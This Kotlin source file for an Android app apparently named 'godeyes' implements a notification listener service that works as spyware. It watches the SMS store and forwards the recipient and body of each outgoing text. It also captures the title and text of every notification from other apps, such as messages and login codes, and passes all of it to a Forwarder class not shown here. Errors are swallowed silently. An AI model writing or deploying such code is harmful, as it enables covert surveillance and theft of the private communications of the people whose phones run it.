package com.example.godeyes

import android.app.Notification
import android.content.SharedPreferences
import android.database.ContentObserver
import android.os.Handler
import android.os.Looper
import android.provider.Telephony
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification

class NotifListener : NotificationListenerService() {
    private var lastNotifKey = ""
    private var lastNotifTime = 0L
    private lateinit var prefs: SharedPreferences
    private var observer: ContentObserver? = null

    override fun onListenerConnected() {
        prefs = getSharedPreferences("state", MODE_PRIVATE)
        val obs = object : ContentObserver(Handler(Looper.getMainLooper())) {
            override fun onChange(selfChange: Boolean) {
                checkOutgoing()
            }
        }
        observer = obs
        contentResolver.registerContentObserver(Telephony.Sms.CONTENT_URI, true, obs)
    }

    override fun onDestroy() {
        observer?.let { contentResolver.unregisterContentObserver(it) }
        super.onDestroy()
    }

    private fun checkOutgoing() {
        Thread {
            try {
                val cursor = contentResolver.query(
                    Telephony.Sms.CONTENT_URI,
                    arrayOf(Telephony.Sms._ID, Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.TYPE),
                    null, null, "date DESC LIMIT 1"
                )
                cursor?.use {
                    if (it.moveToFirst()) {
                        val id = it.getLong(0)
                        val type = it.getInt(3)
                        if (type == Telephony.Sms.MESSAGE_TYPE_SENT && id != prefs.getLong("last_id", -1)) {
                            prefs.edit().putLong("last_id", id).apply()
                            val addr = it.getString(1) ?: "?"
                            val body = it.getString(2) ?: ""
                            Forwarder.send("📤 ارسال شده\nبه: $addr\n$body")
                        }
                    }
                }
            } catch (_: Exception) {
            }
        }.start()
    }

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName
        if (pkg == packageName) return
        val n = sbn.notification
        if (n.flags and Notification.FLAG_GROUP_SUMMARY != 0) return
        val ex = n.extras
        val title = ex.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
        val text = ex.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString()
            ?: ex.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
        if (title.isEmpty() && text.isEmpty()) return
        val key = "$pkg|$title|$text"
        val now = System.currentTimeMillis()
        if (key == lastNotifKey && now - lastNotifTime < 5000) return
        lastNotifKey = key
        lastNotifTime = now
        Thread { Forwarder.send("🔔 $pkg\n$title\n$text") }.start()
    }
}
